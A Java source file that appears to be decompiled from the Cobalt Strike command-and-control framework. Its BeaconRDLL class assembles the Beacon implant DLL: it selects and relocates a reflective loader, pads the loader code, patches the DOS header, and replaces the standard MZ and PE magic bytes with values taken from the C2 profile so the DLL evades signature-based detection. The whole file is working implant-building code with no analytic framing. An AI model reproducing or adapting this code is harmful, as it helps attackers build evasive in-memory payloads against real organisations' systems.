package pe;

import c2profile.Profile;
import common.*;

public class BeaconRDLL {
    protected Profile profile;
    protected String arch;
    protected byte[] MZ_header;
    protected byte[] PE_header;

    public BeaconRDLL(Profile var1, String var2) {
        this.profile = var1;
        this.arch = var2;
        AssertUtils.TestArch(var2);
        this.MZ_header = var1.getStringAsBytes(".stage.magic_mz_" + var2);
        this.PE_header = var1.getStringAsBytes(".stage.magic_pe");
    }

    public byte[] getPatch(int var1) {
        if ("x86".equals(this.arch)) {
            return BeaconLoader.getDOSHeaderPatchX86(this.MZ_header, var1);
        } else {
            return "x64".equals(this.arch) ? BeaconLoader.getDOSHeaderPatchX64(this.MZ_header, var1) : new byte[0];
        }
    }

    public String getLoaderFile() {
        String allocator = this.profile.getString(".stage.allocator");
        String fileName;
        if ("HeapAlloc".equals(allocator)) {
            fileName = "resources/BeaconLoader.HA." + this.arch + ".o";
        } else if ("MapViewOfFile".equals(allocator)) {
            fileName = "resources/BeaconLoader.MVF." + this.arch + ".o";
        } else {
            fileName = "resources/BeaconLoader.VA." + this.arch + ".o";
        }

        return fileName;
    }

    protected byte[] getReflectiveLoaderFunction() {
        String loaderFunction = "getReflectiveLoaderFunction";
        DevLog.log(DevLog.STORY.CS0217, this.getClass(), loaderFunction, "=============================== " + this.getLoaderFile());
        byte[] rLoaderContent = SleevedResource.readResource(this.getLoaderFile());
        OBJExecutableSimple objExecutableSimple = new OBJExecutableSimple(rLoaderContent);
        objExecutableSimple.parse();
        objExecutableSimple.processRelocations();
        if (objExecutableSimple.hasErrors()) {
            CommonUtils.print_error("RDLL parser errors:\n" + objExecutableSimple.getErrors());
            throw new RuntimeException("Can't parser rDLL loader file:\n" + objExecutableSimple.getErrors());
        } else {
            AssertUtils.TestRange(objExecutableSimple.getCodeSize(), 1024, 5120);
            byte[] code = objExecutableSimple.getCode();
            byte[] bytes = new byte[5120];

            for (int i = 0; i < 5120; ++i) {
                bytes[i] = code[i % code.length];
            }

            DevLog.log(DevLog.STORY.CS0217, this.getClass(), loaderFunction, "Returning reflective loader with code length: " + code.length);
            return bytes;
        }
    }

    protected void fixLoaderPE(byte[] var1) {
        if (this.PE_header[0] != 80 || this.PE_header[1] != 69) {
            if (this.PE_header.length == 2) {
                byte[] var2 = new byte[0];
                byte[] var3 = new byte[0];
                if ("x86".equals(this.arch)) {
                    var2 = new byte[]{80, 69, 0, 0, 117, 2};
                    var3 = new byte[]{this.PE_header[0], this.PE_header[1], 0, 0, 117, 2};
                } else if ("x64".equals(this.arch)) {
                    var2 = new byte[]{80, 69, 0, 0, 117, 2};
                    var3 = new byte[]{this.PE_header[0], this.PE_header[1], 0, 0, 117, 2};
                }

                CommonUtils.patch(var1, var2, var3);
            }
        }
    }

    protected void fixLoaderMZ(byte[] var1) {
        if (this.MZ_header.length >= 2) {
            if (this.MZ_header[0] != 77 || this.MZ_header[1] != 90) {
                byte[] var2 = new byte[0];
                byte[] var3 = new byte[0];
                if ("x86".equals(this.arch)) {
                    var2 = new byte[]{77, 90, 0, 0, 117};
                    var3 = new byte[]{this.MZ_header[0], this.MZ_header[1], 0, 0, 117};
                } else if ("x64".equals(this.arch)) {
                    var2 = new byte[]{77, 90, 0, 0, 117};
                    var3 = new byte[]{this.MZ_header[0], this.MZ_header[1], 0, 0, 117};
                }

                CommonUtils.patch(var1, var2, var3);
            }
        }
    }

    protected void setPE(PEParser var1, byte[] var2) {
        if (this.PE_header[0] != 80 || this.PE_header[1] != 69) {
            int var3 = var1.getLocation("header.PE");
            var2[var3] = this.PE_header[0];
            var2[var3 + 1] = this.PE_header[1];
        }
    }

    public byte[] process(byte[] var1, ReflectiveLoaderInfo reflectiveLoaderInfo) {
        PEParser peParser = PEParser.load(var1);
        byte[] var4 = this.getPatch(reflectiveLoaderInfo.offset);
        byte[] var5 = this.getReflectiveLoaderFunction();
        this.fixLoaderMZ(var5);
        this.fixLoaderPE(var5);
        this.setPE(peParser, var1);
        ReflectiveDLL.setReflectiveLoader(peParser, var1, var5, reflectiveLoaderInfo);
        CommonUtils.memcpy(var1, var4, var4.length);
        if ("x64".equals(this.arch)) {
            AssertUtils.Test(peParser.is64(), "Asked to provide x64 patch to x86 Beacon DLL");
        } else {
            AssertUtils.Test(!peParser.is64(), "Asked to provide x86 patch to x64 Beacon DLL");
        }

        AssertUtils.Test(var4.length <= 60, this.arch + " DOS header is too big. Expect a crash");
        AssertUtils.Test(reflectiveLoaderInfo.offset > 0, "Could not find ReflectiveLoader export in DLL");
        return var1;
    }
}
